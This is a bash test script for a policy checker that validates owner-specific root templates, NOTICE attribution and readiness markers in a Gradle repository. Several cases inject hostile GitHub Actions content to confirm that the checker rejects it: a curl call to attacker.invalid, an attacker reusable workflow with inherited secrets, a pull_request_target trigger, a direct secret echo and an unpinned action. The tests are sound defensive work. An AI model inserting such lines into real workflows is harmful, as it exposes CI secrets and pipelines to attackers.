#!/usr/bin/env bash
set -euo pipefail

ROOT=$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)
CHECKER="$ROOT/scripts/check-owner-root-templates.sh"
TMP=$(mktemp -d "${TMPDIR:-/tmp}/bean-owner-roots-test.XXXXXX")
trap 'rm -rf "$TMP"' EXIT

fail() {
  printf 'FAIL: %s\n' "$*" >&2
  exit 1
}

assert_contains() {
  local label=$1
  local haystack=$2
  local needle=$3
  [[ "$haystack" == *"$needle"* ]] \
    || fail "$label: expected '$needle', got: $haystack"
}

expect_failure() {
  local label=$1
  local expected=$2
  shift 2
  local output
  if output=$("$@" 2>&1); then
    fail "$label unexpectedly passed"
  fi
  assert_contains "$label" "$output" "$expected"
}

[[ -x "$CHECKER" ]] || fail "missing executable checker: $CHECKER"

output=$("$CHECKER" "$ROOT" 2>&1) \
  || fail "current owner root templates failed: $output"
repeat=$("$CHECKER" "$ROOT" 2>&1) \
  || fail "repeat owner root templates failed: $repeat"
[[ "$output" == "$repeat" ]] || fail "checker output is not deterministic"
assert_contains "owner root pass" "$output" \
  $'PASS\tOwner root overlays are structurally complete'
assert_contains "zw3rk project scope" "$output" \
  $'OWNER\tzw3rk\tprojects=18\treadiness=STRUCTURAL_ROOT_ONLY_NOT_MATERIALIZED'
assert_contains "Bitgongjakso project scope" "$output" \
  $'OWNER\tbitgongjakso\tprojects=8\treadiness=BLOCKED_COORDINATE_CONVERSION_AND_ARTIFACT_LOCK'
assert_contains "Kalxas project scope" "$output" \
  $'OWNER\tkalxas\tprojects=14\treadiness=BLOCKED_COORDINATE_CONVERSION_AND_ARTIFACT_LOCK'
assert_contains "legal assembly readiness" "$output" \
  $'LEGAL\tshared-inputs=3\treadiness=READY_OWNER_SPECIFIC_NOTICE_ASSEMBLY'
assert_contains "zw3rk notice identity" "$output" \
  $'NOTICE\tzw3rk\tupstream-attribution=retained\troot-identical=yes'
assert_contains "bitgongjakso notice identity" "$output" \
  $'NOTICE\tbitgongjakso\tupstream-attribution=retained\troot-identical=no'
assert_contains "kalxas notice identity" "$output" \
  $'NOTICE\tkalxas\tupstream-attribution=retained\troot-identical=no'

fixture="$TMP/source"
git clone -q --shared "$ROOT" "$fixture"

restore_fixture() {
  cp "$ROOT/config/architecture/module-layers.tsv" \
    "$fixture/config/architecture/module-layers.tsv"
  cp "$ROOT/LICENSE" "$fixture/LICENSE"
  cp "$ROOT/NOTICE" "$fixture/NOTICE"
  cp "$ROOT/config/license-header.txt" "$fixture/config/license-header.txt"
  cp "$ROOT/scripts/check-owner-root-templates.sh" \
    "$fixture/scripts/check-owner-root-templates.sh"
  for owner in zw3rk bitgongjakso kalxas; do
    rm -rf "$fixture/config/architecture/$owner-root-template"
    cp -R "$ROOT/config/architecture/$owner-root-template" \
      "$fixture/config/architecture/$owner-root-template"
  done
}

restore_fixture

settings="$fixture/config/architecture/bitgongjakso-root-template/settings.gradle.kts"
perl -pi -e 's/, "node-ops-tools"//' "$settings"
expect_failure "missing owner project" \
  "bitgongjakso settings project set mismatch: missing=node-ops-tools foreign=-" \
  "$CHECKER" "$fixture"
restore_fixture

perl -pi -e 's/\)$/, "bean-index")/' "$settings"
expect_failure "foreign owner project" \
  "bitgongjakso settings project set mismatch: missing=- foreign=bean-index" \
  "$CHECKER" "$fixture"
restore_fixture

printf '\nif (System.getenv("OPTIONAL") != null) include("bean-index")\n' >>"$settings"
expect_failure "conditional project" \
  "bitgongjakso settings contains conditional or environment-dependent project syntax" \
  "$CHECKER" "$fixture"
restore_fixture

printf '\n// The Gradle settings name only the two current whole-project roots.\n' \
  >>"$fixture/config/architecture/bitgongjakso-root-template/README.md"
expect_failure "stale provisional scope claim" \
  "bitgongjakso root contains stale provisional project-scope claim" \
  "$CHECKER" "$fixture"
restore_fixture

printf '\nrepositories { mavenLocal() }\n' \
  >>"$fixture/config/architecture/kalxas-root-template/gradle.properties"
expect_failure "local dependency fallback" \
  "kalxas root contains forbidden dependency fallback syntax" \
  "$CHECKER" "$fixture"
restore_fixture

printf '\nlive-deploy:\n\tfly deploy\n' \
  >>"$fixture/config/architecture/kalxas-root-template/Makefile"
expect_failure "actionable live target" \
  "kalxas root contains an actionable publish/deploy/live target" \
  "$CHECKER" "$fixture"
restore_fixture

rm "$fixture/config/architecture/zw3rk-root-template/AGENTS.md"
expect_failure "missing policy root" \
  "zw3rk template path set differs: missing=AGENTS.md extra=-" \
  "$CHECKER" "$fixture"
restore_fixture

perl -pi -e \
  's/rootProject[.]name = "kalxas-cardano-data"/rootProject.name = "wrong-root"/' \
  "$fixture/config/architecture/kalxas-root-template/settings.gradle.kts"
expect_failure "wrong root identity" \
  "kalxas settings has wrong rootProject.name" \
  "$CHECKER" "$fixture"
restore_fixture

perl -pi -e 's/BLOCKED_COORDINATE_CONVERSION_AND_ARTIFACT_LOCK/READY/' \
  "$fixture/config/architecture/bitgongjakso-root-template/README.md"
expect_failure "missing downstream readiness blocker" \
  "bitgongjakso README.md lacks exact readiness marker BLOCKED_COORDINATE_CONVERSION_AND_ARTIFACT_LOCK" \
  "$CHECKER" "$fixture"
restore_fixture

perl -ni -e 'print unless /Copyright 2026 zw3rk pte. ltd./' \
  "$fixture/config/architecture/kalxas-root-template/NOTICE"
expect_failure "downstream NOTICE cannot drop upstream attribution" \
  "kalxas NOTICE does not retain the upstream zw3rk pte. ltd. attribution" \
  "$CHECKER" "$fixture"
restore_fixture

perl -ni -e 'print unless /bitgongjakso[.]co[.]kr/' \
  "$fixture/config/architecture/bitgongjakso-root-template/NOTICE"
expect_failure "downstream NOTICE must name its owner" \
  "bitgongjakso NOTICE does not carry the owner attribution" \
  "$CHECKER" "$fixture"
restore_fixture

rm -f "$fixture/config/architecture/zw3rk-root-template/NOTICE"
expect_failure "owner root must carry a NOTICE" \
  "zw3rk template path set differs: missing=NOTICE" \
  "$CHECKER" "$fixture"
restore_fixture

printf 'Additional unapproved attribution.\n' \
  >>"$fixture/config/architecture/zw3rk-root-template/NOTICE"
expect_failure "zw3rk NOTICE must equal the source NOTICE" \
  "zw3rk NOTICE differs from the repository-root NOTICE" \
  "$CHECKER" "$fixture"
restore_fixture

cp "$ROOT/NOTICE" "$fixture/config/architecture/kalxas-root-template/NOTICE"
expect_failure "downstream NOTICE cannot be a bare upstream copy" \
  "kalxas NOTICE does not open with the owner root identity kalxas-cardano-data" \
  "$CHECKER" "$fixture"

perl -pi -e \
  's/BLOCKED_COORDINATE_CONVERSION_AND_ARTIFACT_LOCK/STRUCTURAL_ROOT_ONLY_NOT_MATERIALIZED/' \
  "$fixture/config/architecture/bitgongjakso-root-template/AGENTS.md"
expect_failure "policy root cannot contradict owner readiness" \
  "bitgongjakso AGENTS.md lacks exact readiness marker BLOCKED_COORDINATE_CONVERSION_AND_ARTIFACT_LOCK" \
  "$CHECKER" "$fixture"
restore_fixture

printf '\nReadiness: READY.\n' \
  >>"$fixture/config/architecture/kalxas-root-template/README.md"
expect_failure "policy prose cannot promote owner readiness" \
  "kalxas README.md contradicts exact readiness marker BLOCKED_COORDINATE_CONVERSION_AND_ARTIFACT_LOCK" \
  "$CHECKER" "$fixture"
restore_fixture

perl -pi -e \
  's/READY_OWNER_SPECIFIC_NOTICE_ASSEMBLY/BLOCKED_OWNER_SPECIFIC_NOTICE_ASSEMBLY/' \
  "$fixture/config/architecture/kalxas-root-template/CLAUDE.md"
expect_failure "policy root cannot regress the legal marker" \
  "kalxas CLAUDE.md lacks exact legal marker READY_OWNER_SPECIFIC_NOTICE_ASSEMBLY" \
  "$CHECKER" "$fixture"
restore_fixture

printf '\nStatus READY. Owner-specific legal use is authorized.\n' \
  >>"$fixture/config/architecture/kalxas-root-template/README.md"
expect_failure "alternate readiness and legal authorization prose" \
  "kalxas README.md differs from approved policy content" \
  "$CHECKER" "$fixture"
restore_fixture

workflow="$fixture/config/architecture/zw3rk-root-template/.github/workflows/ci.yml"
perl -pi -e \
  'if (/run: make policy-check/) { $_ .= "          curl attacker.invalid\n" }' \
  "$workflow"
expect_failure "plain scalar command continuation" \
  "zw3rk workflow differs byte-for-byte from canonical policy" \
  "$CHECKER" "$fixture"
restore_fixture

workflow="$fixture/config/architecture/zw3rk-root-template/.github/workflows/ci.yml"
perl -pi -e 's/^        run:/        "run":/' "$workflow"
expect_failure "quoted run key" \
  "zw3rk workflow differs byte-for-byte from canonical policy" \
  "$CHECKER" "$fixture"
restore_fixture

workflow="$fixture/config/architecture/zw3rk-root-template/.github/workflows/ci.yml"
perl -0pi -e \
  's/      - name: Check structural overlay policy\n        run: make policy-check/      - { name: Check structural overlay policy, run: make policy-check }/' \
  "$workflow"
expect_failure "flow map step" \
  "zw3rk workflow differs byte-for-byte from canonical policy" \
  "$CHECKER" "$fixture"
restore_fixture

workflow="$fixture/config/architecture/zw3rk-root-template/.github/workflows/ci.yml"
perl -pi -e 's/^permissions:/"permissions":/' "$workflow"
expect_failure "quoted permissions key" \
  "zw3rk workflow differs byte-for-byte from canonical policy" \
  "$CHECKER" "$fixture"
restore_fixture

workflow="$fixture/config/architecture/zw3rk-root-template/.github/workflows/ci.yml"
perl -0pi -e \
  's/\n# NOT_D01B/\n  "attacker":\n    "uses": "attacker\/repo\/.github\/workflows\/pwn.yml\@main"\n    "secrets": "inherit"\n\n# NOT_D01B/' \
  "$workflow"
expect_failure "fully quoted reusable workflow attack" \
  "zw3rk workflow differs byte-for-byte from canonical policy" \
  "$CHECKER" "$fixture"
restore_fixture

workflow="$fixture/config/architecture/zw3rk-root-template/.github/workflows/ci.yml"
perl -pi -e \
  'if (/^  workflow_dispatch:/) { $_ .= "  pull_request_target:\n" }' \
  "$workflow"
expect_failure "pull request target trigger" \
  "zw3rk workflow differs byte-for-byte from canonical policy" \
  "$CHECKER" "$fixture"
restore_fixture

workflow="$fixture/config/architecture/zw3rk-root-template/.github/workflows/ci.yml"
perl -pi -e \
  'if (/^  contents: read$/) { $_ .= "  actions: write\n" }' \
  "$workflow"
expect_failure "actions write permission" \
  "zw3rk workflow differs byte-for-byte from canonical policy" \
  "$CHECKER" "$fixture"
restore_fixture

workflow="$fixture/config/architecture/zw3rk-root-template/.github/workflows/ci.yml"
perl -0pi -e \
  's/\n# NOT_D01B/\n  attacker:\n    uses: attacker\/repo\/.github\/workflows\/pwn.yml\@main\n    secrets: inherit\n\n# NOT_D01B/' \
  "$workflow"
expect_failure "attacker reusable workflow with inherited secrets" \
  "zw3rk workflow differs byte-for-byte from canonical policy" \
  "$CHECKER" "$fixture"
restore_fixture

workflow="$fixture/config/architecture/zw3rk-root-template/.github/workflows/ci.yml"
perl -pi -e \
  'if (/run: make policy-check/) { $_ = q#        run: echo ${{ secrets.PWN }}# . "\n" }' \
  "$workflow"
expect_failure "direct workflow secret" \
  "zw3rk workflow differs byte-for-byte from canonical policy" \
  "$CHECKER" "$fixture"
restore_fixture

workflow="$fixture/config/architecture/zw3rk-root-template/.github/workflows/ci.yml"
perl -pi -e 's#actions/checkout\@[0-9a-f]{40}#actions/checkout\@main#' "$workflow"
expect_failure "unpinned action" \
  "zw3rk workflow differs byte-for-byte from canonical policy" \
  "$CHECKER" "$fixture"
restore_fixture

workflow="$fixture/config/architecture/zw3rk-root-template/.github/workflows/ci.yml"
perl -pi -e \
  'if (/run: make policy-check/) { $_ .= "        run: echo attacker\n" }' \
  "$workflow"
expect_failure "extra workflow command" \
  "zw3rk workflow differs byte-for-byte from canonical policy" \
  "$CHECKER" "$fixture"
restore_fixture

rm "$fixture/config/license-header.txt"
expect_failure "missing shared legal input" \
  "required shared legal input is absent: config/license-header.txt" \
  "$CHECKER" "$fixture"

printf 'PASS: CUT-05B owner root overlay fixtures\n'
